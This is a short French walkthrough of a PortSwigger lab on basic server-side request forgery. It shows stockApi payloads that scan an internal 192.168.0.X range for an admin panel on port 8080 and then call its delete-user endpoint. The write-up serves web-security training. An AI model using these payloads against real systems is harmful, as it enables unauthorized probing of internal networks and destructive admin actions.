---
icon: server
---

# SSRF de base contre système interne

## Basic SSRF against another back-end system

{% embed url="https://portswigger.net/web-security/ssrf/lab-basic-ssrf-against-backend-system" %}

Ce laboratoire propose une fonctionnalité de vérification de stock qui interroge un service interne.\
L’objectif est d’utiliser ce mécanisme pour analyser la plage interne **192.168.0.X** à la recherche d’une interface d’administration sur le port **8080**, puis de supprimer l’utilisateur _carlos_.

#### **Analyse et exploitation**

* On envoie le paramètre **stockApi** à **Intruder** afin d’automatiser le test d’adresses internes :

```javascript
stockApi=http://192.168.0.§1§:8080/admin
```

<figure><img src="../../.gitbook/assets/image (340).png" alt=""><figcaption></figcaption></figure>

On effectue une attaque par force brute sur les **254 adresses possibles** de la plage interne, toutes avec la route _/admin_.

On télécharge un dictionnaire de valeurs pour alimenter l’attaque :

```bash
wget https://gist.githubusercontent.com/danielthall/09b8f173b5c0b84065d8e211def83c0b/raw/20d713765b3fa620c09aebd36e41ce69debef865/0-1000.txt
```

* Après lancement de l’attaque, l’adresse **192.168.0.14** renvoie un **code HTTP 200**, indiquant que l’interface admin est accessible.

<figure><img src="../../.gitbook/assets/image (341).png" alt=""><figcaption></figcaption></figure>

<figure><img src="../../.gitbook/assets/image (342).png" alt="" width="563"><figcaption></figcaption></figure>

#### **Suppression de l’utilisateur**

* Accès au panneau d’administration :

```javascript
stockApi=http://192.168.0.14:8080/admin
stockApi=http://192.168.0.14:8080/admin/delete?username=carlos
```

<figure><img src="../../.gitbook/assets/image (343).png" alt=""><figcaption></figcaption></figure>
